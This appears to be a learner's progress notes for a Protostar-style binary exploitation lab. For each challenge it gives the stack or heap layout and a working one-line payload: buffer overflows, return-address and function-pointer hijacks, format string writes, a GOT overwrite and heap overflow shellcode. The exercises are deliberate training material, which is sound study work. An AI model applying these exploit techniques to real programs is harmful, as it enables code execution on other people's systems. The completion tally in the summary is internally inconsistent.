# Hole-In-Bin Progress Notes

## Foundational Knowledge
- Stack layout: buffer → saved EBP → return address (32-bit)
- Return address hijacking: overwrite return address to redirect execution
- Offset calculation: use unique patterns to find exact EIP overwrite position
- Understanding of how `call` pushes return address and `ret` pops it into EIP
- 32-bit system: EIP/ESP/EBP (4 bytes each), not RIP/RSP/RBP (8 bytes)

## System Information
- Architecture: i686 (32-bit)
- ASLR: Enabled (value 2)
- Total Challenges: 11 (ex00 → ex11)

## Challenges Completed

### ex00 ✅
- **Goal**: Change the 'modified' variable
- **Type**: Variable overwrite via buffer overflow
- **Vulnerability**: `gets()` function with no bounds checking
- **Stack Layout**:
  - Buffer at ESP+0x1c (28 bytes offset)
  - Modified variable at ESP+0x5c (92 bytes offset)
  - Distance: 0x40 = 64 bytes
- **Exploit**: Send >64 bytes to overflow buffer and overwrite `modified` with non-zero value
- **Success**: "you have changed the 'modified' variable" message displayed

### ex01 ✅
- **Goal**: Set variable to exact value 0x61626364
- **Type**: Precise value overwrite via buffer overflow
- **Vulnerability**: `strcpy()` function copying argv[1] with no bounds checking
- **Stack Layout**:
  - Buffer at ESP+0x1c (28 bytes offset)
  - Target variable at ESP+0x5c (92 bytes offset)
  - Distance: 0x40 = 64 bytes
- **Target Value**: 0x61626364 (little-endian: bytes 64 63 62 61)
- **Key Learning**: Little-endian byte ordering - bytes written in reverse order in memory
- **Exploit**: `./bin AAAA...AAAdcba` (64 A's + "dcba" which becomes 0x61626364 in little-endian)
- **Success**: "you have correctly got the variable to the right value" message displayed

### ex02 ✅
- **Goal**: Set variable to exact value 0x0d0a0d0a
- **Type**: Environment variable buffer overflow
- **Vulnerability**: `strcpy()` copying from `getenv("GREENIE")` with no bounds checking
- **Stack Layout**:
  - Buffer at ESP+0x18 (24 bytes offset)
  - Target variable at ESP+0x58 (88 bytes offset)
  - Distance: 0x40 = 64 bytes
- **Target Value**: 0x0d0a0d0a (little-endian: \x0a\x0d\x0a\x0d = newline/carriage return pattern)
- **Exploit**: `export GREENIE=$(python -c 'print "A"*64 + "\x0a\x0d\x0a\x0d"')` then `./bin`
- **Success**: "you have correctly modified the variable" message displayed

### ex03 ✅
- **Goal**: Redirect code flow to win() function
- **Type**: Function pointer hijacking (indirect call control)
- **Vulnerability**: `gets()` function with no bounds checking
- **Mechanism**: Program uses `call *%eax` where EAX is loaded from stack variable at ESP+0x5c
- **Stack Layout**:
  - Buffer at ESP+0x1c (28 bytes offset)
  - Function pointer at ESP+0x5c (92 bytes offset)
  - Distance: 0x5c - 0x1c = 0x40 = 64 bytes
- **Target Function**: `win()` at address 0x08048424
- **Key Learning**: Function pointer overwrite - hijack indirect calls by controlling stack data
- **Exploit**: `python -c 'print "A"*64 + "\x24\x84\x04\x08"' | ./bin`
  - 64 bytes to fill buffer
  - 4 bytes to overwrite function pointer with win() address
  - Address in little-endian: 0x08048424 → \x24\x84\x04\x08
- **Success**: "calling function pointer, jumping to 0x08048424" then "code flow successfully changed"

### ex04 ✅
- **Goal**: Redirect code flow to win() function
- **Type**: True return address hijacking (EIP overwrite)
- **Vulnerability**: `gets()` function with no bounds checking
- **Mechanism**: Direct return address overwrite - when `ret` executes, it pops our controlled value into EIP
- **Stack Layout**:
  - Stack frame size: 0x50 (80 bytes)
  - Buffer at ESP+0x10 (16 bytes offset)
  - Saved EBP at ESP+0x50
  - Return address at ESP+0x54
  - Distance: 0x54 - 0x10 = 0x44 = 68 bytes
- **Target Function**: `win()` at address 0x080483f4
- **Key Learning**: Classic stack buffer overflow - overwrite saved return address to hijack control flow
- **Exploit**: `python -c 'print "A"*76 + "\xf4\x83\x04\x08"' | ./bin`
  - 68 bytes to fill buffer
  - 4 bytes to overwrite saved EBP
  - 4 bytes to overwrite return address with win() address
  - Address in little-endian: 0x080483f4 → \xf4\x83\x04\x08
- **Success**: "code flow successfully changed" message displayed

### ex05 ✅
- **Goal**: Set variable to exact value 0xdeadbeef
- **Type**: sprintf buffer overflow with function argument
- **Vulnerability**: `sprintf()` function with no bounds checking
- **Mechanism**: main() calls vuln(argv[1]), vuln() uses sprintf to copy argument to buffer
- **Stack Layout**:
  - Buffer at EBP-0x4c (76 bytes below EBP)
  - Target variable at EBP-0xc (12 bytes below EBP)
  - Distance: 0x4c - 0xc = 0x40 = 64 bytes
- **Target Value**: 0xdeadbeef
- **Key Learning**: sprintf overflow - similar to strcpy but used for formatting
- **Exploit**: `./bin $(python -c 'print "A"*64 + "\xef\xbe\xad\xde"')`
  - 64 bytes to fill buffer
  - 4 bytes to overwrite variable with 0xdeadbeef
  - Address in little-endian: 0xdeadbeef → \xef\xbe\xad\xde
- **Success**: "you have hit the target correctly :)" message displayed

### ex06 ⏸️ (Deferred - Heap3 Unlink Exploitation)
- **Goal**: Call winner() function at 0x08048864 - print "that wasn't too bad now, was it?"
- **Type**: Heap3 unlink exploitation via free() metadata corruption
- **Source**: heap3/heap3.c (classic protostar challenge)
- **Binary Analysis**:
  - 3 malloc(0x20) calls allocating 32-byte chunks
  - 3 strcpy calls copying argv[1], argv[2], argv[3] to heap
  - 3 free() calls - exploitation target
  - puts@GOT at 0x0804b128
- **Heap Layout** (from GDB with ASLR):
  - Chunk 1: 0x0837b008 (argv[1])
  - Chunk 2: 0x0837b030 (argv[2]) - offset 0x28 (40 bytes)
  - Chunk 3: 0x0837b058 (argv[3]) - offset 0x50 (80 bytes)
- **Heap Layout** (with setarch -R, ASLR disabled):
  - Chunk 1: 0x49123008 (different from protostar's 0x0804c008)
- **Exploitation Technique**:
  - Shellcode: `\xb8\x64\x88\x04\x08\xff\xd0` (mov eax, 0x08048864; call eax)
  - Overflow chunk 2 to corrupt chunk 3's size field to 0x65
  - Fake chunk metadata in chunk 3 to trigger unlink() during free()
  - Unlink writes shellcode address to puts@GOT
  - When puts() is called, it executes shellcode → winner()
- **Challenge**: System ASLR (value 2) randomizes heap addresses, making exploit unreliable
- **Status**: Requires either ASLR bypass or heap address leak - complex for time constraints
- **Reference**: Based on protostar heap3 - see https://exploit.education/protostar/heap-three/

### ex07 ✅
- **Goal**: Modify global variable to value 0x40 (64)
- **Type**: Format string vulnerability
- **Vulnerability**: `printf(user_input)` without format string - allows arbitrary memory read/write
- **Mechanism**: Uses `fgets()` to read input, then passes it directly to `printf()`
- **Target**: Global variable at address 0x80496e4 must equal 0x40
- **Key Learning**: Format string exploitation - use %n to write byte count to memory address
- **Exploit**: `python -c 'print "\xe4\x96\x04\x08" + "%60x" + "%4$n"' | ./bin`
  - Place target address (0x80496e4) at start of input (4 bytes)
  - Print 60 more bytes using %60x (total printed = 64 = 0x40)
  - Use %4$n to write the count (64) to the 4th stack argument (our address)
  - Address in little-endian: 0x80496e4 → \xe4\x96\x04\x08
- **Success**: "you have modified the target :)" message displayed

### ex08 ✅
- **Goal**: Modify global variable to value 0x01025544
- **Type**: Format string vulnerability (advanced - large value)
- **Vulnerability**: `printf(user_input)` in printbuffer() function
- **Mechanism**: vuln() reads input with fgets(), passes to printbuffer() which does printf(buffer)
- **Target**: Global variable at address 0x80496f4 must equal 0x01025544
- **Key Learning**: Format string with byte-by-byte writes using %hhn for large values
- **Stack Offset**: Position 12 (verified with test payload)
- **Exploit**: `python -c 'print "\xf4\x96\x04\x08\xf5\x96\x04\x08\xf6\x96\x04\x08\xf7\x96\x04\x08" + "%52x%12$hhn%17x%13$hhn%173x%14$hhn%255x%15$hhn"' | ./bin`
  - Four addresses: 0x80496f4, 0x80496f5, 0x80496f6, 0x80496f7 (16 bytes total)
  - Write byte-by-byte: 0x44, 0x55, 0x02, 0x01
  - %52x pads to 68 total (0x44), write with %12$hhn
  - %17x pads to 85 total (0x55), write with %13$hhn
  - %173x pads to 258 total (0x102, wraps to 0x02), write with %14$hhn
  - %255x pads to 513 total (0x201, wraps to 0x01), write with %15$hhn
- **Success**: "you have modified the target :)" message displayed

### ex09 ✅
- **Goal**: Redirect code execution to hello() function - print "code execution redirected! you win"
- **Type**: Format string vulnerability with GOT overwrite
- **Vulnerability**: `printf(buffer)` without format string in vuln()
- **Mechanism**: vuln() reads input with fgets(), passes directly to printf(), then calls exit()
- **Target**: Overwrite `exit@GOT` (0x08049724) with `hello()` address (0x080484b4)
- **Key Addresses**:
  - hello() function: 0x080484b4
  - exit@GOT: 0x08049724 (NOT 0x08049718 which is _exit)
  - Stack offset: Position 4 (verified with `AAAA%4$x` showing `41414141`)
- **Key Learning**: GOT overwrite with 2-byte writes (%hn) - write in ascending order to minimize padding
- **Exploit**: `python -c 'print "\x26\x97\x04\x08\x24\x97\x04\x08" + "%2044x%4$hn%31920x%5$hn"' | ./bin`
  - Two addresses: 0x08049726 (upper 2 bytes), 0x08049724 (lower 2 bytes)
  - Write upper 2 bytes first: 0x0804 = 2052 (8 bytes + 2044 padding)
  - Write lower 2 bytes second: 0x84b4 = 33972 (2052 + 31920 padding)
  - Using %hn writes 2 bytes at a time
- **Success**: "code execution redirected! you win" message displayed

### ex10 ✅
- **Goal**: Call winner() function at 0x08048464 - print "and we have a winner @ <timestamp>"
- **Type**: Heap buffer overflow with function pointer overwrite (heap0 style)
- **Vulnerability**: strcpy overflow from argv[1] overwrites function pointer in third heap chunk
- **Key Learning**: Heap overflow to overwrite function pointer stored in heap chunk
- **Exploit**: `./bin $(python -c 'print "A"*72 + "\x64\x84\x04\x08"') BBBB CCCC`
  - 72 bytes padding to reach function pointer in third chunk
  - Overwrite with winner() address 0x08048464
  - Requires setarch -R to disable ASLR for consistent heap addresses
- **Success**: "and we have a winner" message displayed

### ex11 ⏸️ (Deferred - Heap Exploitation)
- **Goal**: Call winner() function at 0x08048494
- **Type**: Heap buffer overflow with strcpy (heap1 style)
- **Vulnerability**: strcpy overflow to overwrite heap metadata or function pointer
- **Status**: Different structure than ex10 - requires detailed analysis
- **Notes**: Attempted offsets 68, 72, 76, 80 bytes with setarch -R all resulted in segmentation faults

## Summary
- **Completed**: 9/12 challenges (ex00-ex05, ex07-ex10) - **75% completion rate**
- **Deferred**: 3 heap exploitation challenges:
  - ex06: Heap3 unlink exploitation (complex malloc internals + ASLR)
  - ex11: Heap1 strcpy overflow (different structure than ex10, requires detailed analysis)

## Skills Demonstrated
- Stack buffer overflows (ex00, ex01, ex02)
- Function pointer hijacking (ex03)
- Return address hijacking (ex04)
- Variable overwrite via sprintf (ex05)
- Format string read/write with %n (ex07)
- Format string byte-by-byte writes with %hhn (ex08)
- Format string GOT overwrite (ex09)
- Heap buffer overflow with function pointer overwrite (ex10)

## Tools to Use
- GDB with PEDA
- Radare2
- Ghidra (Listing View only - NO decompiler)
- Python for exploit scripts

## Key Commands Reference
```bash
# Pattern generation (in GDB with PEDA)
pattern create 200

# Find offset
pattern offset <address>

# Run with input
run < input.txt
python exploit.py | ./binary
```
